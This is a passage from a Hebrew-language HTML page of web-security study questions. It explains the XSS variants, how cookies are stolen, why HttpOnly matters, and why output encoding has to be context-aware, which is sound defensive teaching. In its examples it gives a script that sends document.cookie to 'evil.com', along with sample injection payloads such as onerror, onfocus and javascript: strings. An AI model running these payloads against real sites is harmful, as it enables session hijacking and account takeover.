...`) $\to$ הקורבן לוחץ על הקישור $\to$ השרת מקבל את הבקשה, שותל את ערך הפרמטר בתוך דף התוצאות, ומחזיר אותו בתגובה $\to$ דפדפן הקורבן מריץ את הסקריפט.
                        - <em>רמת סיכון:</em> דורש פיתוי המשתמש ללחיצה על קישור.
                        3. <strong>DOM-Based XSS - סוג 0:</strong>
                        - <em>מסלול הנתונים:</em> המטען אינו מעובד כלל ע"י שרת ה-Web!
                        - הכל מתרחש ב-Client-Side: קוד JavaScript מקומי קורא מתוך **מקור (Source)** בלתי מהימן (למשל `location.hash` או `location.search`) וכותב אותו ישירות לתוך **מבלע (Sink)** מסוכן כגון:
                        $$\text{element.innerHTML} = \text{location.hash}; \quad \text{or} \quad \text{eval}(...);$$
                        - אם התוקף שולח קישור עם `#<img src=x onerror=alert(1)>`, הטקסט שאחרי ה-# (Fragment) אפילו אינו נשלח לשרת בבקשת ה-HTTP!
                    </p>
                    <p>
                        <strong>⚠️ מלכודות נפוצות ומקרי קצה:</strong>
                        שרתי WAF רבים מנתחים את תעבורת ה-HTTP לשרת. מכיוון שה-Fragment (`#`) נשאר בדפדפן ולא מגיע לשרת, ה-WAF עיוור לחלוטין למתקפות DOM-Based המועברות דרך ה-Hash.
                    </p>
                    <div class="p-2.5 rounded-xl bg-blue-100/60 text-blue-900 text-xs font-semibold">
                        🎯 שורה תחתונה ומסקנה טכנית: Stored נשמר במסד ופוגע בכל המבקרים; Reflected משתקף דרך בקשת השרת לקורבן בודד; DOM-Based מתרחש כולו בצד הלקוח בעת העברת מידע מ-Source (כמו `location.hash`) ל-Sink (כמו `innerHTML`) ללא שום מעורבות של השרת.
                    </div>
                </div>
            </details>

            <!-- Q 6.5.2 -->
            <details class="group border border-slate-200 rounded-2xl bg-white p-4 transition-all shadow-sm">
                <summary class="cursor-pointer font-bold text-xs md:text-sm text-slate-900 flex items-center justify-between list-none">
                    <span>שאלה 6.5.2: כיצד מתבצעת גניבת עוגיית הזדהות (Session Hijacking) באמצעות סקריפט XSS, ומהו המנגנון המדויק שבאמצעותו דגל `HttpOnly` מנטרל מתקפה זו?</span>
                    <span class="text-blue-500 group-open:rotate-180 transition-transform font-mono text-sm">▼</span>
                </summary>
                <div class="mt-3 pt-3 border-t border-slate-200 text-xs md:text-sm text-slate-700 leading-relaxed space-y-2.5">
                    <div class="p-2.5 bg-amber-50/60 rounded-lg border border-amber-200 text-amber-900 font-medium">
                        <strong>🎯 שאלת הרקע והדילמה:</strong> המטרה העיקרית של תוקף המנצל XSS היא להתחזות לקורבן מבלי לדעת את סיסמתו. כיצד קוד JS שרץ בהקשר האתר ניגש למזהה ההפעלה (`PHPSESSID` / `session_token`), ומדוע הגדרת תכונה אחת בכותרת ה-HTTP חוסמת את הגישה לסקריפטים?
                    </div>
                    <p>
                        <strong>💡 רקע והסבר אינטואיטיבי:</strong> חשבו על כספת בבנק: הפקיד בבנק זקוק לטביעת האצבע שלכם כדי לבצע פעולות בשמכם. אם אתם משאירים עותק של טביעת האצבע על השולחן (`document.cookie`), כל מי שעובר ליד יכול להעתיק אותה. דגל `HttpOnly` הוא כמו תא משוריין בתוך הכספת: רק הבנקאי הראשי (פרוטוקול ה-HTTP עצמו) מורשה להסתכל פנימה, ואף אדם זר (שום סקריפט JS) אינו רשאי לגעת בו!
                    </p>
                    <p>
                        <strong>🔬 ניתוח אלגוריתמי וטכנולוגי מפורט:</strong>
                        1. <strong>זרימת מתקפת Session Theft ללא HttpOnly:</strong>
                        - התוקף מזריק:
                        $$<\text{script}> \text{fetch}('http://evil.com/steal?c=' + \text{encodeURIComponent}(\mathbf{document.cookie})); </\text{script}>$$
                        - דפדפן הקורבן טוען את הדף, ה-JavaScript ניגש לאובייקט ה-DOM של ה-Document וקורא את ה-Property:
                        $$document.cookie \implies \text{"session\_id=3a8f9c1b4d2e"}$$
                        - הסקריפט שולח בקשת HTTP שקטה לשרת של התוקף. התוקף מעתיק את הערך לעוגיות הדפדפן שלו, מרענן את הדף – ונכנס לחשבון הקורבן באופן מיידי!
                        2. <strong>מנגנון הפעולה של דגל `HttpOnly`:</strong>
                        - בעת יצירת העוגייה, השרת מחזיר את הכותרת:
                        $$\text{Set-Cookie: session\_id=3a8f9c1b4d2e; Path=/; Secure; }\mathbf{HttpOnly}$$
                        - <em>התנהגות הדפדפן:</em> מנוע הדפדפן ישלח את העוגייה **בכל בקשת HTTP/HTTPS** יוצאת לשרת באופן אוטומטי (כך שהמשתמש ממשיך להיות מזוהה לחלוטין מול השרת).
                        - <em>חסימת ה-DOM:</em> מנוע ה-JavaScript חוסם לחלוטין כל קריאה או כתיבה לעוגייה זו דרך `document.cookie`. עבור הסקריפט, העוגייה פשוט אינה קיימת!
                        3. <strong>האם HttpOnly פותר את כל בעיות ה-XSS?</strong>
                        - **חד משמעית לא!**
                        - גם עם `HttpOnly`, תוקף שמריץ XSS שולט בדפדפן הקורבן: הוא יכול לבצע פעולות בשמו ברקע באמצעות AJAX/Fetch (מתקפת XSS-driven CSRF), לשנות את תוכן הדף כדי להציג טופס כוזב ולגנוב סיסמאות (Defacement / Phishing), להאזין להקשות מקלדת (Keylogger), או להשתמש ב-WebRTC לחשיפת IP פנימי.
                    </p>
                    <p>
                        <strong>⚠️ מלכודות נפוצות ומקרי קצה:</strong>
                        אם השרת מאפשר שימוש במתודת HTTP `TRACE`, תוקף יכול לנצל פגיעות Cross-Site Tracing (XST) כדי לגרום לדפדפן לשלוח בקשת TRACE ולקרוא את כותרות ה-HTTP המוחזרות ב-Body (כולל עוגיות HttpOnly). לכן חובה לבטל TRACE בשרת.
                    </p>
                    <div class="p-2.5 rounded-xl bg-blue-100/60 text-blue-900 text-xs font-semibold">
                        🎯 שורה תחתונה ומסקנה טכנית: `HttpOnly` מונע מקוד JavaScript לגשת ל-`document.cookie` ובכך מונע גניבה ישירה של מזהה ההפעלה, אך אינו מונע מהתוקף להריץ פקודות בשם המשתמש (CSRF) או לבצע Phishing מתוך הדף.
                    </div>
                </div>
            </details>

            <!-- Q 6.5.3 -->
            <details class="group border border-slate-200 rounded-2xl bg-white p-4 transition-all shadow-sm">
                <summary class="cursor-pointer font-bold text-xs md:text-sm text-slate-900 flex items-center justify-between list-none">
                    <span>שאלה 6.5.3: מדוע קידוד פלט (Output Encoding) חייב להיות תלוי-הקשר (Context-Aware), וכיצד קידוד HTML Entity סטנדרטי נכשל בתוך תגיות סקריפט או מאפייני אירועים?</span>
                    <span class="text-blue-500 group-open:rotate-180 transition-transform font-mono text-sm">▼</span>
                </summary>
                <div class="mt-3 pt-3 border-t border-slate-200 text-xs md:text-sm text-slate-700 leading-relaxed space-y-2.5">
                    <div class="p-2.5 bg-amber-50/60 rounded-lg border border-amber-200 text-amber-900 font-medium">
                        <strong>🎯 שאלת הרקע והדילמה:</strong> מפתחים רבים משתמשים בפונקציה הגלובלית `htmlspecialchars($input)` וסבורים שהם מוגנים הרמטית מכל סוגי ה-XSS. מדוע קידוד כזה מגן מעולה כאשר הקלט מוצג ב-Body, אך קורס לחלוטין אם הקלט מוצב בתוך מאפיין `href` או בתוך משתנה JavaScript?
                    </div>
                    <p>
                        <strong>💡 רקע והסבר אינטואיטיבי:</strong> חשבו על כללי נימוס: כשאתם מגיעים לפגישה עסקית אתם לובשים חליפה, כשאתם הולכים לים אתם לובשים בגד ים, וכשאתם יוצאים לריצה אתם נועלים נעלי ספורט. אם תלבשו חליפה לשחייה בים – תטבעו! אותו דבר בקוד: הדפדפן מחזיק מפרשים שונים (HTML Parser, CSS Parser, JavaScript Parser, URL Parser). כל מפרש מפענח תווים לפי שפה אחרת, והקידוד חייב להתאים בדיוק למפרש שאליו הקלט נכנס!
                    </p>
                    <p>
                        <strong>🔬 ניתוח אלגוריתמי וטכנולוגי מפורט:</strong>
                        1. <strong>הקשר גוף ה-HTML (HTML Body Context):</strong>
                        - מיקום: `<div>$input</div>`.
                        - סכנה: הזרקת תגיות כגון `<script>` או `<img>`.
                        - פתרון: קידוד HTML Entities:
                        $$< \ \implies \ \&\text{lt}; \quad > \ \implies \ \&\text{gt}; \quad \& \ \implies \ \&\text{amp}; \quad " \ \implies \ \&\text{quot};$$
                        - המפרש של ה-HTML מציג את הסימן על המסך מבלי לייצר צומת חדש ב-DOM.
                        2. <strong>הקשר מאפיין HTML (Attribute Context):</strong>
                        - מיקום: `<input type="text" value="$input">`.
                        - סכנה: סגירת המרכאות והוספת Event Handler: `" onfocus="alert(1)`.
                        - פתרון: קידוד מחמיר של גרשיים ומרכאות.
                        3. <strong>הקשר כתובת URL / קישור (URL Context):</strong>
                        - מיקום: `<a href="$input">Click Here</a>`.
                        - סכנה: התוקף מזין פרוטוקול פסבדו: `javascript:alert(1)`.
                        - *מדוע HTML Encoding נכשל?* אם נקודד ל-HTML Entities, הדפדפן עדיין יפענח את הקישור בעת הלחיצה ויריץ את הסקריפט!
                        - פתרון: אימות מחמיר שה-URL מתחיל ב-`http://` או `https://` בלבד (Whitelisting).
                        4. <strong>הקשר JavaScript (Script Context):</strong>
                        - מיקום: `<script> let name = "$input"; 